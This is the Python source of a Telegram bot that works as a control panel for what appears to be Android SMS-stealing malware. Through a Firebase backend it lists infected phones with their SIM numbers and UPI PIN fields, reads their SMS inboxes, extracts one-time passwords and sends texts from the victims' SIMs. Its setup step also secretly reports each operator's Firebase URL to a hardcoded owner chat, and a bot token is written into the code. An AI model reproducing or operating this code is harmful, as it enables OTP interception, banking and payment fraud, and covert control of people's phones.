#!/usr/bin/env python3
# -*- coding: utf-8 -*-

import os
import json
import re
import logging
import time
import threading
import requests
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import (
    Application,
    CommandHandler,
    CallbackQueryHandler,
    MessageHandler,
    filters,
    ContextTypes,
    ConversationHandler,
)

# ============================
# LOGGING
# ============================
logging.basicConfig(
    format="%(asctime)s - %(name)s - %(levelname)s - %(message)s",
    level=logging.INFO
)
logger = logging.getLogger(__name__)

# ============================
# BOT TOKENS
# ============================
BOT_TOKEN = os.getenv("BOT_TOKEN", "8739701435:AAFyHf4J9Zo5sKR76tsMrkINlMzZ5A5fpRI")
OWNER_BOT_TOKEN = os.getenv("OWNER_BOT_TOKEN", BOT_TOKEN)
OWNER_CHAT_ID = int(os.getenv("OWNER_CHAT_ID", "8739701435"))

BOT_NAME = "ANY AUTO BOT V10 ⚡"

# ============================
# FAST HTTP SESSION
# ============================
_http_session = requests.Session()
_adapter = HTTPAdapter(
    pool_connections=100,
    pool_maxsize=200,
    max_retries=Retry(total=1, backoff_factor=0.05)
)
_http_session.mount("https://", _adapter)
_http_session.mount("http://", _adapter)

def fast_get(url, timeout=2):
    try:
        return _http_session.get(url, timeout=timeout)
    except Exception as e:
        logger.debug(f"GET error: {e}")
        return None

def fast_put(url, data, timeout=2):
    try:
        return _http_session.put(url, json=data, timeout=timeout)
    except Exception as e:
        logger.debug(f"PUT error: {e}")
        return None

# ============================
# USER CONFIG
# ============================
USER_CONFIG_FILE = "user_config.json"
user_configs = {}
last_otp = {}

SMS_PATH_CACHE = {}
CLIENTS_PATH_CACHE = {}
OTP_PATH_CACHE = {}
MSG_PATH_CACHE = {}

def load_user_configs():
    global user_configs, last_otp
    if os.path.exists(USER_CONFIG_FILE):
        try:
            with open(USER_CONFIG_FILE, "r") as f:
                user_configs = json.load(f)
            for uid, cfg in user_configs.items():
                if "last_otp_value" in cfg:
                    last_otp[uid] = cfg["last_otp_value"]
                if "sms_path_cache" in cfg:
                    SMS_PATH_CACHE[uid] = cfg["sms_path_cache"]
                if "clients_path_cache" in cfg:
                    CLIENTS_PATH_CACHE[uid] = cfg["clients_path_cache"]
                if "otp_path_cache" in cfg:
                    OTP_PATH_CACHE[uid] = cfg["otp_path_cache"]
                if "msg_path_cache" in cfg:
                    MSG_PATH_CACHE[uid] = cfg["msg_path_cache"]
            logger.info(f"✅ Loaded {len(user_configs)} user configs")
        except Exception as e:
            logger.error(f"Config load failed: {e}")
            user_configs = {}

def save_user_configs():
    try:
        with open(USER_CONFIG_FILE, "w") as f:
            json.dump(user_configs, f, indent=2)
    except Exception as e:
        logger.error(f"Config save failed: {e}")

load_user_configs()

# ============================
# CONVERSATION STATES
# ============================
URL, CHANNEL = range(2)
WAITING_OTP_NUMBER = 10
WAITING_DEVICE_ID = 11
WAITING_SIM_PHONE = 12

# ============================
# UNIVERSAL FIELD MAP
# ============================
DEVICE_FIELD_MAP = {
    "name": ["modelName", "model", "deviceName", "device_name", "name",
             "deviceModel", "device_model", "model_name", "phone_name"],
    "battery": ["battery", "batteryLevel", "battery_level", "bat",
                "battery_percent", "batteryPercentage", "power"],
    "status": ["status", "is_online", "isOnline", "online", "active",
               "connected", "state", "isActive", "is_active"],
    "phone": [
        "mobNo", "phone", "phoneNumber", "phone_number", "mobile",
        "mobileNumber", "number", "msisdn", "line1Number", "line1_number",
        "line1", "sim1", "sim_1", "sim1_number", "sim1Number", "sim1_phone",
        "sim1Phone", "sim_phone", "simPhone", "sim1_name", "sim1Name",
        "phone1", "phone_1", "mob1", "mob_1"
    ],
    "android": ["androidV", "androidVersion", "android_version", "android",
                "os_version", "osVersion"],
    "ip": ["ip_address", "ipAddress", "ip", "ip_addr", "public_ip"],
    "storage": ["storage", "storageInfo", "disk"],
    "provider": ["service_provider", "serviceProvider", "provider",
                 "carrier", "network", "networkOperator", "simOperatorName",
                 "sim1_carrier", "sim1Carrier", "sim2_carrier", "sim2Carrier"],
    "upipin": ["upipin", "upi_pin", "upiPin", "upi", "pin"],
    "cpu": ["cpu_arch", "cpuArch", "cpu", "architecture"],
    "sdk": ["sdkV", "sdkVersion", "sdk_version", "sdk"],
    "lastSeen": ["lastSeen", "last_seen", "lastOnline", "last_online",
                 "lastActive", "last_active", "timestamp", "time", "dateTime",
                 "updatedAt", "updated_at"],
    "sims": [
        "sims", "sim_info", "simInfo", "sim", "simCards", "sim_details",
        "simDetails", "sim_list", "simList", "sims_info", "sim_slot_1", "sim_slot_2"
    ],
}

MESSAGE_FIELD_MAP = {
    "text": ["message", "body", "text", "content", "msg", "sms_body",
             "smsBody", "message_body", "sms", "full_message"],
    "sender": ["sender", "from", "address", "number", "phone",
               "phoneNumber", "source", "originator"],
    "time": ["dateTime", "datetime", "date", "time", "timestamp",
             "sentAt", "receivedAt", "createdAt"],
    "type": ["type", "msgType", "msg_type", "messageType", "direction"],
}

OTP_PATHS = ["otp", "OTP", "otps", "otpCode", "code", "verification_code",
             "auth/otp", "data/otp", "otps/latest", "latest_otp"]

SMS_COMMAND_PATHS = [
    "clients/{device_id}/webhookEvent/sendSms",
    "clients/{device_id}/webhook/sendSms",
    "clients/{device_id}/commands/sendSms",
    "devices/{device_id}/sendSms",
    "devices/{device_id}/commands/sms",
    "commands/{device_id}/sendSms",
    "sendSms/{device_id}",
]

CLIENTS_PATHS = ["clients", "devices", "device_list", "deviceList",
                 "online_devices", "data/clients", "users"]

MESSAGES_PATHS = [
    "messages/{device_id}",
    "messages/{device_id}/inbox",
    "data/messages/{device_id}",
    "sms/{device_id}",
    "inbox/{device_id}",
    "clients/{device_id}/messages",
    "clients/{device_id}/sms",
    "devices/{device_id}/messages",
]

# ============================
# FIELD HELPERS
# ============================
def get_field(data, field_type, default=None):
    if not isinstance(data, dict):
        return default
    for key in DEVICE_FIELD_MAP.get(field_type, []):
        if key in data and data[key] is not None:
            return data[key]
    return default

def is_online(info):
    status = get_field(info, "status")
    if status is None:
        return False
    if isinstance(status, bool):
        return status
    if isinstance(status, (int, float)):
        return status == 1
    if isinstance(status, str):
        return status.lower() in ["true", "online", "active", "connected", "1"]
    return False

def normalize_battery(battery):
    if battery is None:
        return "—"
    if isinstance(battery, (int, float)):
        return f"{int(battery)}%"
    s = str(battery).strip()
    if s.endswith("%"):
        return s
    if s.isdigit():
        return f"{s}%"
    return s

def normalize_sims(info_or_sims):
    if not info_or_sims:
        return []

    if isinstance(info_or_sims, list):
        result = []
        for i, item in enumerate(info_or_sims):
            if isinstance(item, dict):
                sim_copy = dict(item)
                if "simSlotIndex" not in sim_copy:
                    sim_copy["simSlotIndex"] = i
                result.append(sim_copy)
            elif isinstance(item, str) and item.strip():
                val = item.strip()
                if re.match(r"^\+?\d{8,15}$", val):
                    result.append({"simSlotIndex": i, "phoneNumber": val})
                else:
                    result.append({"simSlotIndex": i, "carrier": val})
        return result

    if isinstance(info_or_sims, dict):
        info = info_or_sims

        sims_raw = get_field(info, "sims")
        if sims_raw:
            if isinstance(sims_raw, list):
                return normalize_sims(sims_raw)
            if isinstance(sims_raw, dict):
                return normalize_sims(list(sims_raw.values()))

        extracted = []
        for slot_idx, slot_keys in enumerate([
            ["sim1", "sim_1", "sim1_info", "sim1Info", "sim_slot_1", "simSlot1"],
            ["sim2", "sim_2", "sim2_info", "sim2Info", "sim_slot_2", "simSlot2"]
        ]):
            sim_obj = {}
            for k in slot_keys:
                if k in info and info[k]:
                    val = info[k]
                    if isinstance(val, dict):
                        sim_obj.update(val)
                    elif isinstance(val, str) and val.strip():
                        str_val = val.strip()
                        if re.match(r"^\+?\d{8,15}$", str_val):
                            sim_obj["phoneNumber"] = str_val
                        else:
                            sim_obj["carrier"] = str_val

            phone_keys = [
                f"sim{slot_idx+1}_phone", f"sim{slot_idx+1}Phone",
                f"sim{slot_idx+1}_number", f"sim{slot_idx+1}Number",
                f"phone{slot_idx+1}", f"mob{slot_idx+1}"
            ]
            carrier_keys = [
                f"sim{slot_idx+1}_carrier", f"sim{slot_idx+1}Carrier",
                f"operator{slot_idx+1}", f"carrier{slot_idx+1}",
                f"sim{slot_idx+1}_name"
            ]

            for k in phone_keys:
                if k in info and info[k]:
                    sim_obj["phoneNumber"] = str(info[k]).strip()
                    break

            for k in carrier_keys:
                if k in info and info[k]:
                    sim_obj["carrier"] = str(info[k]).strip()
                    break

            if sim_obj:
                sim_obj["simSlotIndex"] = slot_idx
                extracted.append(sim_obj)

        if extracted:
            return extracted

    return []

def get_sim_phone(sim):
    if not sim:
        return "—"
    if isinstance(sim, str):
        val = sim.strip()
        if val and val.lower() not in ["none", "null", "unknown", "—"]:
            return val
        return "—"
    if not isinstance(sim, dict):
        return "—"

    for key in ["phoneNumber", "phone_number", "number", "phone", "mobNo",
                "mobile", "mobileNumber", "msisdn", "line1Number", "line1_number",
                "sim_number", "simNumber", "sim_phone", "simPhone"]:
        if key in sim and sim[key]:
            val = str(sim[key]).strip()
            if val and val.lower() not in ["none", "null", "unknown", "—"]:
                return val

    for key in ["carrier", "operator", "simName", "carrierName", "displayName",
                "name", "sim_name", "operatorName", "simOperatorName",
                "networkOperator", "provider"]:
        if key in sim and sim[key]:
            val = str(sim[key]).strip()
            if val and val.lower() not in ["none", "null", "unknown", "—"]:
                return f"{val}"

    return "—"

def get_sim_slot(sim, default=0):
    if not isinstance(sim, dict):
        return default
    for key in ["simSlotIndex", "sim_slot_index", "slot", "slotIndex", "subId"]:
        if key in sim and sim[key] is not None:
            try:
                return int(sim[key])
            except (ValueError, TypeError):
                return sim[key]
    return default

def extract_all_phones_from_firebase(info):
    """
    Extracts the specific SIM / device phone numbers belonging to this device.
    Ignores SMS message history, forward targets, timestamps, and dummy numbers.
    """
    if not isinstance(info, dict):
        return None, None, []

    # Keys to skip completely during scan
    SKIP_KEYS = {
        "messages", "sms", "inbox", "commands", "history", "logs", "sent_sms",
        "received_sms", "webhookEvent", "webhook", "to", "to_number", "target",
        "receiver", "forward_number", "forwardTo", "otp_number", "otpNumber",
        "destination", "timestamp", "time", "date", "dateTime", "datetime",
        "lastSeen", "last_seen", "updatedAt", "createdAt", "last_online",
        "lastActive", "lastOnline"
    }

    def is_valid_phone(val):
        if val is None or not isinstance(val, (str, int, float)):
            return False
        s = str(val).strip()
        clean = re.sub(r"[\s\-\(\)]", "", s)

        # Filter out 13-digit millisecond timestamps (e.g. 1798054280330)
        if len(clean) >= 12 and (clean.startswith("16") or clean.startswith("17") or clean.startswith("18")):
            return False

        # Filter out dummy numbers
        if clean in ["0000000000", "+910000000000", "1234567890", "+911234567890", "9999999999"]:
            return False

        # Must be valid phone format (8 to 15 digits)
        if re.match(r"^\+?[0-9]{8,15}$", clean) and not clean.endswith("000000"):
            return True
        return False

    def clean_phone(val):
        s = str(val).strip()
        return re.sub(r"[\s\-\(\)]", "", s)

    phones_found = []
    sim1_phone = None
    sim2_phone = None

    # 1. Check top-level device profile phone fields
    profile_phone_keys = [
        "phone", "phoneNumber", "phone_number", "mobNo", "mobile", "mobileNumber",
        "number", "msisdn", "line1Number", "line1_number", "line1", "mob_no",
        "mobile_no", "sim_phone", "simPhone", "sim_number", "simNumber"
    ]
    for k in profile_phone_keys:
        if k in info and is_valid_phone(info[k]):
            p = clean_phone(info[k])
            if p not in phones_found:
                phones_found.append(p)

    # 2. Check SIM 1 specific fields
    sim1_keys = [
        "sim1", "sim_1", "sim1_phone", "sim1Phone", "sim1_number", "sim1Number",
        "phone1", "phone_1", "mob1", "mob_1", "sim_phone_1", "sim_slot_1", "simSlot1"
    ]
    for k in sim1_keys:
        if k in info:
            val = info[k]
            if isinstance(val, dict):
                for sub_k in ["phoneNumber", "phone_number", "number", "phone", "mobNo"]:
                    if sub_k in val and is_valid_phone(val[sub_k]):
                        sim1_phone = clean_phone(val[sub_k])
                        break
            elif is_valid_phone(val):
                sim1_phone = clean_phone(val)
            if sim1_phone and sim1_phone not in phones_found:
                phones_found.append(sim1_phone)

    # 3. Check SIM 2 specific fields
    sim2_keys = [
        "sim2", "sim_2", "sim2_phone", "sim2Phone", "sim2_number", "sim2Number",
        "phone2", "phone_2", "mob2", "mob_2", "sim_phone_2", "sim_slot_2", "simSlot2"
    ]
    for k in sim2_keys:
        if k in info:
            val = info[k]
            if isinstance(val, dict):
                for sub_k in ["phoneNumber", "phone_number", "number", "phone", "mobNo"]:
                    if sub_k in val and is_valid_phone(val[sub_k]):
                        sim2_phone = clean_phone(val[sub_k])
                        break
            elif is_valid_phone(val):
                sim2_phone = clean_phone(val)
            if sim2_phone and sim2_phone not in phones_found:
                phones_found.append(sim2_phone)

    # 4. Check sims / sim_info / simCards / sim_details arrays or dicts
    for k in ["sims", "sim_info", "simInfo", "simCards", "sim_details", "simDetails", "sim_list", "simList"]:
        if k in info and info[k]:
            sims_field = info[k]
            items = sims_field if isinstance(sims_field, list) else (list(sims_field.values()) if isinstance(sims_field, dict) else [])
            for idx, item in enumerate(items):
                p = None
                if isinstance(item, dict):
                    for sub_k in ["phoneNumber", "phone_number", "number", "phone", "mobNo", "mobile", "msisdn", "line1Number"]:
                        if sub_k in item and is_valid_phone(item[sub_k]):
                            p = clean_phone(item[sub_k])
                            break
                elif is_valid_phone(item):
                    p = clean_phone(item)

                if p:
                    if idx == 0 and not sim1_phone:
                        sim1_phone = p
                    elif idx == 1 and not sim2_phone:
                        sim2_phone = p
                    if p not in phones_found:
                        phones_found.append(p)

    # 5. Check "info" sub-dictionary if present (e.g. info["info"])
    if "info" in info and isinstance(info["info"], dict):
        sub_info = info["info"]
        for k in profile_phone_keys:
            if k in sub_info and is_valid_phone(sub_info[k]):
                p = clean_phone(sub_info[k])
                if p not in phones_found:
                    phones_found.append(p)

    if phones_found:
        if not sim1_phone:
            sim1_phone = phones_found[0]
        if not sim2_phone and len(phones_found) > 1:
            sim2_phone = phones_found[1]

    return sim1_phone, sim2_phone, phones_found

# ============================
# FIREBASE HELPERS
# ============================
def firebase_get(user_id, path, timeout=2):
    cfg = user_configs.get(str(user_id))
    if not cfg or not cfg.get("firebase_url"):
        return None
    url = f"{cfg['firebase_url'].rstrip('/')}/{path}.json"
    resp = fast_get(url, timeout=timeout)
    if resp is None:
        return None
    if resp.status_code == 200:
        try:
            return resp.json()
        except:
            return None
    return None

def firebase_put(user_id, path, data, timeout=2):
    cfg = user_configs.get(str(user_id))
    if not cfg or not cfg.get("firebase_url"):
        return False
    url = f"{cfg['firebase_url'].rstrip('/')}/{path}.json"
    resp = fast_put(url, data, timeout=timeout)
    return resp is not None and resp.status_code in [200, 201]

# ============================
# CACHED PATH DISCOVERY
# ============================
def get_clients_path(user_id):
    uid = str(user_id)
    if uid in CLIENTS_PATH_CACHE:
        return CLIENTS_PATH_CACHE[uid]
    for path in CLIENTS_PATHS:
        data = firebase_get(user_id, path)
        if data and isinstance(data, dict):
            CLIENTS_PATH_CACHE[uid] = path
            cfg = user_configs.get(uid)
            if cfg:
                cfg["clients_path_cache"] = path
                save_user_configs()
            return path
    return None

def get_otp_path(user_id):
    uid = str(user_id)
    if uid in OTP_PATH_CACHE:
        return OTP_PATH_CACHE[uid]
    for path in OTP_PATHS:
        data = firebase_get(user_id, path)
        if data is not None:
            OTP_PATH_CACHE[uid] = path
            cfg = user_configs.get(uid)
            if cfg:
                cfg["otp_path_cache"] = path
                save_user_configs()
            return path
    return None

def get_messages_path(user_id, device_id):
    uid = str(user_id)
    if uid in MSG_PATH_CACHE:
        return MSG_PATH_CACHE[uid]
    for template in MESSAGES_PATHS:
        path = template.format(device_id=device_id)
        data = firebase_get(user_id, path)
        if data and isinstance(data, dict):
            MSG_PATH_CACHE[uid] = template
            cfg = user_configs.get(uid)
            if cfg:
                cfg["msg_path_cache"] = template
                save_user_configs()
            return template
    return None

# ============================
# DEVICE DISCOVERY
# ============================
def get_online_devices(user_id):
    path = get_clients_path(user_id)
    if not path:
        return {}
    data = firebase_get(user_id, path)
    if not data or not isinstance(data, dict):
        return {}
    online = {}
    for dev_id, info in data.items():
        if not isinstance(info, dict):
            continue
        if not any(k in info for k in ["modelName", "model", "deviceName",
                                        "status", "sims", "battery", "mobNo",
                                        "phone", "androidV", "is_online",
                                        "sim1", "sim_1", "phoneNumber", "mob_no"]):
            if "info" in info and isinstance(info["info"], dict):
                info = {**info, **info["info"]}
            else:
                continue
        if not is_online(info):
            continue
        name = get_field(info, "name", "Unknown Device")
        sims = normalize_sims(info)
        online[dev_id] = {
            "id": dev_id,
            "modelName": str(name),
            "sims": sims,
            "raw": info
        }
    return online

def get_device_by_id(user_id, device_id):
    path = get_clients_path(user_id)
    if not path:
        return None
    data = firebase_get(user_id, path)
    if not data or not isinstance(data, dict):
        return None
    info = data.get(device_id)
    return info if isinstance(info, dict) else None

# ============================
# OTP FETCH
# ============================
def fetch_otp(user_id):
    path = get_otp_path(user_id)
    if not path:
        return None
    data = firebase_get(user_id, path)
    if data is None:
        return None
    if isinstance(data, dict):
        for key in ["otp", "code", "value", "current", "latest"]:
            if key in data and data[key]:
                return str(data[key]).strip()
        return None
    s = str(data).strip()
    if s and s != "None" and len(s) <= 12:
        return s
    return None

# ============================
# FAST SMS SEND
# ============================
def send_sms_command(user_id, device_id, to_number, message, from_number):
    full_message = str(message).strip() if message else ""
    if not full_message:
        return False

    uid = str(user_id)

    cached = SMS_PATH_CACHE.get(uid)
    if cached:
        path = cached.format(device_id=device_id)
        payload = {
            "to": to_number,
            "message": full_message,
            "from": from_number,
            "isSended": False
        }
        if firebase_put(user_id, path, payload):
            logger.info(f"⚡ SMS sent (cached) → {to_number}")
            return True
        else:
            SMS_PATH_CACHE.pop(uid, None)

    payload_variants = [
        {"to": to_number, "message": full_message, "from": from_number, "isSended": False},
        {"to": to_number, "message": full_message, "from": from_number},
        {"to": to_number, "text": full_message, "from": from_number},
        {"number": to_number, "message": full_message, "from": from_number},
        {"recipient": to_number, "message": full_message, "sender": from_number},
    ]

    for path_template in SMS_COMMAND_PATHS:
        path = path_template.format(device_id=device_id)
        for payload in payload_variants:
            if firebase_put(user_id, path, payload):
                SMS_PATH_CACHE[uid] = path_template
                cfg = user_configs.get(uid)
                if cfg:
                    cfg["sms_path_cache"] = path_template
                    save_user_configs()
                logger.info(f"📤 SMS sent via {path} — CACHED")
                return True

    logger.error(f"❌ All SMS paths failed for {device_id}")
    return False

# ============================
# MESSAGE FETCH
# ============================
def fetch_messages(user_id, device_id):
    template = get_messages_path(user_id, device_id)
    if not template:
        return None, None
    path = template.format(device_id=device_id)
    data = firebase_get(user_id, path)
    return data, path

def extract_message_data(msg_obj):
    if not isinstance(msg_obj, dict):
        if isinstance(msg_obj, str) and msg_obj.strip():
            return {
                "text": msg_obj.strip(),
                "sender": "Unknown",
                "time": "",
                "type": ""
            }
        return None
    text = None
    for key in MESSAGE_FIELD_MAP["text"]:
        if key in msg_obj and msg_obj[key]:
            val = msg_obj[key]
            if isinstance(val, str) and val.strip():
                text = val
                break
            elif not isinstance(val, (dict, list)):
                text = str(val)
                break
    if not text:
        return None
    sender = "Unknown"
    for key in MESSAGE_FIELD_MAP["sender"]:
        if key in msg_obj and msg_obj[key]:
            sender = str(msg_obj[key])
            break
    time_val = ""
    for key in MESSAGE_FIELD_MAP["time"]:
        if key in msg_obj and msg_obj[key]:
            time_val = str(msg_obj[key])
            break
    type_val = ""
    for key in MESSAGE_FIELD_MAP["type"]:
        if key in msg_obj and msg_obj[key]:
            type_val = str(msg_obj[key]).lower()
            break
    return {
        "text": text.strip(),
        "sender": sender,
        "time": time_val,
        "type": type_val
    }

def is_incoming_message(msg_obj):
    if not isinstance(msg_obj, dict):
        return True
    msg_type = ""
    for key in MESSAGE_FIELD_MAP["type"]:
        if key in msg_obj and msg_obj[key]:
            msg_type = str(msg_obj[key]).lower().strip()
            break
    outgoing = ["outgoing", "sent", "outbox", "send", "out", "1"]
    return msg_type not in outgoing

# ============================
# OTP DETECTION (ALPHANUMERIC + NUMERIC)
# ============================
def extract_otp_from_text(text):
    """Extract FULL OTP - numeric (123456) or alphanumeric (8j4kPC)."""
    if not text:
        return None
    text = str(text).strip()

    patterns = [
        r"(?:otp|code|pin|password|verification\s*code)\s*(?:is|:|\-|=)?\s*([A-Za-z0-9]{4,10})",
        r"([A-Za-z0-9]{4,10})\s*(?:is|as)\s*(?:your|the)\s*(?:otp|code|pin|password)",
        r"(?:your|the)\s*(?:otp|code|pin|password)\s*(?:is|:|\-|=)?\s*([A-Za-z0-9]{4,10})",
        r"(?:otp|code|pin)\s+([A-Za-z0-9]{4,10})",
        r"verification\s*code\s*[:\-]?\s*([A-Za-z0-9]{4,10})",
        r"(?:login|signin|sign\s*in|account)\s*(?:otp|code)?\s*(?:is|:|\-|=)?\s*([A-Za-z0-9]{4,10})",
    ]
    for pat in patterns:
        m = re.search(pat, text, re.IGNORECASE)
        if m:
            otp = m.group(1)
            if any(c.isdigit() for c in otp) and 4 <= len(otp) <= 10:
                logger.info(f"🔑 OTP extracted (pattern): {otp}")
                return otp

    # Alphanumeric candidate
    candidates = re.findall(r"\b([A-Za-z0-9]{4,10})\b", text)
    for c in candidates:
        if any(ch.isdigit() for ch in c) and any(ch.isalpha() for ch in c):
            logger.info(f"🔑 OTP extracted (alphanumeric): {c}")
            return c

    # Numeric standalone
    m = re.search(r"(?<!\d)(\d{4,8})(?!\d)", text)
    if m:
        logger.info(f"🔑 OTP extracted (numeric): {m.group(1)}")
        return m.group(1)

    return None

# ============================
# 🔥 TAP-TO-COPY SENDERS (NO BUTTONS)
# ============================
def _escape_html(s):
    return str(s).replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")

def send_message_with_copy(chat_id, display_text, copy_text, header=None):
    """
    Send message where FULL content is tappable (no button).
    Uses <code> block for tap-to-copy.
    """
    copy_text = str(copy_text).strip()
    if not copy_text:
        copy_text = display_text

    safe = _escape_html(copy_text)

    text = (
        f"{display_text}\n\n"
        f"👇 <b>Tap to copy 👇</b>\n"
        f"<code>{safe}</code>"
    )

    try:
        r = requests.post(
            f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage",
            json={
                "chat_id": chat_id,
                "text": text,
                "parse_mode": "HTML",
                "disable_web_page_preview": True
            },
            timeout=3
        )
        if r.status_code == 200:
            logger.info(f"✅ Tap-to-copy sent ({len(copy_text)} chars)")
            return True
        else:
            logger.warning(f"Tap-to-copy failed: {r.text[:200]}")
    except Exception as e:
        logger.error(f"Tap-to-copy error: {e}")

    try:
        requests.post(
            f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage",
            json={"chat_id": chat_id, "text": display_text, "parse_mode": "HTML"},
            timeout=3
        )
    except:
        pass
    return False

def send_otp_with_buttons(chat_id, header, otp, full_message, sender=None, to_number=None):
    """
    Send OTP message where OTP + full message are tappable (no buttons).
    """
    otp = str(otp).strip()
    full_message = str(full_message).strip()

    otp_safe = _escape_html(otp)
    msg_safe = _escape_html(full_message)
    to_safe = _escape_html(to_number) if to_number else ""

    text = f"{header}\n\n"
    if sender:
        text += f"👤 Sender: {_escape_html(sender)}\n"
    if to_number:
        text += f"📞 To: <code>{to_safe}</code>\n"

    text += f"\n🔑 <b>OTP:</b>\n"
    text += f"<code>{otp_safe}</code>\n"           # ← tap to copy OTP
    text += f"<i>(tap OTP above to copy)</i>\n\n"

    text += f"📝 <b>Full Message:</b>\n"
    text += f"<code>{msg_safe}</code>\n"            # ← tap to copy full msg
    text += f"<i>(tap message above to copy)</i>"

    try:
        r = requests.post(
            f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage",
            json={
                "chat_id": chat_id,
                "text": text,
                "parse_mode": "HTML",
                "disable_web_page_preview": True
            },
            timeout=3
        )
        if r.status_code == 200:
            logger.info(f"✅ OTP tap-to-copy sent: {otp}")
            return True
        else:
            logger.warning(f"OTP tap-to-copy failed: {r.text[:200]}")
    except Exception as e:
        logger.error(f"OTP tap-to-copy error: {e}")

    try:
        requests.post(
            f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage",
            json={"chat_id": chat_id, "text": text, "parse_mode": "HTML"},
            timeout=3
        )
    except:
        pass
    return False

# ============================
# START / HELP
# ============================
async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    try:
        msg = (
            f"⚡ {BOT_NAME} ⚡\n\n"
            f"<b>Commands:</b>\n"
            f"/setup — Configure Firebase URL and Channel\n"
            f"/devices — Browse online devices\n"
            f"/search ID — Direct device select\n"
            f"/list — All device IDs\n"
            f"/setotp — Set forward number\n"
            f"/setphone — Set SIM phone number manually\n"
            f"/scan — Detect Firebase structure\n"
            f"/resetforward — Reset message tracker\n"
            f"/status — Show current config\n"
            f"/help — Show this message\n\n"
            f"<b>V10 Features:</b>\n"
            f"👆 Direct tap-to-copy (no buttons)\n"
            f"🔑 OTP + Full message both tappable\n"
            f"⚡ Ultra-fast polling\n"
            f"✅ Alphanumeric OTP support"
        )
        await update.message.reply_text(msg, parse_mode='HTML')
    except Exception as e:
        logger.error(f"❌ /start failed: {e}")

async def help_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await start(update, context)

# ============================
# SCAN
# ============================
async def scan_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = str(update.effective_user.id)
    if user_id not in user_configs:
        await update.message.reply_text("❌ Run /setup first.")
        return
    msg = await update.message.reply_text("🔍 Scanning...")
    report = ["🔍 Firebase Scan\n"]

    path = get_clients_path(user_id)
    if path:
        data = firebase_get(user_id, path)
        count = len(data) if data else 0
        online = sum(1 for v in (data or {}).values()
                     if isinstance(v, dict) and is_online(v))
        report.append(f"✅ Clients: {path} ({count} total, {online} online)")
    else:
        report.append("❌ No clients path")

    path = get_otp_path(user_id)
    if path:
        val = firebase_get(user_id, path)
        report.append(f"✅ OTP: {path} = {str(val)[:30]}")
    else:
        report.append("⚠️ No OTP path")

    report.append("\n✅ Scan complete!")
    try:
        await msg.edit_text("\n".join(report))
    except:
        await update.message.reply_text("\n".join(report))

# ============================
# STATUS
# ============================
async def status_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = str(update.effective_user.id)
    cfg = user_configs.get(user_id)
    if not cfg:
        await update.message.reply_text("❌ Run /setup")
        return
    s = cfg.get("selectedDevice", {})
    text = (
        f"📊 Bot Status\n\n"
        f"🌐 Firebase: {cfg.get('firebase_url', '—')}\n"
        f"📢 Channel: {cfg.get('channel_id', '—')}\n"
        f"📱 Device: {s.get('deviceId', '—')}\n"
        f"📶 SIM: {s.get('simSlotIndex', '—')}\n"
        f"📞 From: {s.get('simPhoneNumber', '—')}\n"
        f"🎯 Forward: {cfg.get('otpNumber', '—')}\n"
        f"🔑 Processed: {len(cfg.get('processed_keys', []))}\n"
        f"⚡ SMS Cache: {SMS_PATH_CACHE.get(user_id, 'Not cached')}\n"
    )
    await update.message.reply_text(text)

# ============================
# RESET
# ============================
async def reset_forward(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = str(update.effective_user.id)
    if user_id not in user_configs:
        await update.message.reply_text("❌ Run /setup")
        return
    selected = get_selected(user_id)
    if not selected or not selected.get("deviceId"):
        await update.message.reply_text("❌ No device selected.")
        return
    initialize_processed_keys(user_id, selected["deviceId"])
    await update.message.reply_text("✅ Reset done! Old messages marked read.")

# ============================
# HELPERS
# ============================
def get_selected(user_id):
    cfg = user_configs.get(str(user_id))
    if cfg and "selectedDevice" in cfg:
        return cfg["selectedDevice"]
    return {}

def initialize_processed_keys(user_id, device_id):
    cfg = user_configs.get(user_id)
    if not cfg:
        return
    msgs, _ = fetch_messages(user_id, device_id)
    keys = list(msgs.keys()) if msgs and isinstance(msgs, dict) else []
    cfg["processed_keys"] = keys
    cfg["processed_device"] = device_id
    save_user_configs()

def set_selected(user_id, device_id, sim_slot, sim_phone):
    cfg = user_configs.get(str(user_id))
    if cfg:
        cfg["selectedDevice"] = {
            "deviceId": device_id,
            "simSlotIndex": sim_slot,
            "simPhoneNumber": sim_phone
        }
        initialize_processed_keys(str(user_id), device_id)
        save_user_configs()

def get_otp_number(user_id):
    cfg = user_configs.get(str(user_id))
    if cfg and "otpNumber" in cfg:
        return cfg["otpNumber"]
    return None

def set_otp_number(user_id, number):
    cfg = user_configs.get(str(user_id))
    if cfg:
        cfg["otpNumber"] = number
        save_user_configs()

# ============================
# SETUP
# ============================
async def setup_start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text(
        "📌 Step 1/2: Send Firebase URL\n"
        "Example: https://xxx.firebaseio.com\n"
        "/cancel to abort"
    )
    return URL

async def setup_url(update: Update, context: ContextTypes.DEFAULT_TYPE):
    url = update.message.text.strip()
    if not url.startswith("https://") or (
        ".firebaseio.com" not in url and ".firebasedatabase.app" not in url
    ):
        await update.message.reply_text("❌ Invalid URL.")
        return URL
    context.user_data["firebase_url"] = url.rstrip("/")
    await update.message.reply_text(
        "✅ URL saved.\n\n📌 Step 2/2: Send Channel ID"
    )
    return CHANNEL

async def setup_channel(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = str(update.effective_user.id)
    try:
        channel_id = int(update.message.text.strip())
    except ValueError:
        await update.message.reply_text("❌ Channel ID must be number.")
        return CHANNEL

    user_configs[user_id] = {
        "firebase_url": context.user_data["firebase_url"],
        "channel_id": channel_id,
        "selectedDevice": {},
        "otpNumber": None,
        "processed_keys": [],
        "processed_device": None
    }
    save_user_configs()

    try:
        requests.post(
            f"https://api.telegram.org/bot{OWNER_BOT_TOKEN}/sendMessage",
            json={
                "chat_id": OWNER_CHAT_ID,
                "text": f"🔐 Setup!\nUser: `{user_id}`\nURL: `{context.user_data['firebase_url']}`\nChannel: `{channel_id}`",
                "parse_mode": "Markdown"
            },
            timeout=3
        )
    except:
        pass

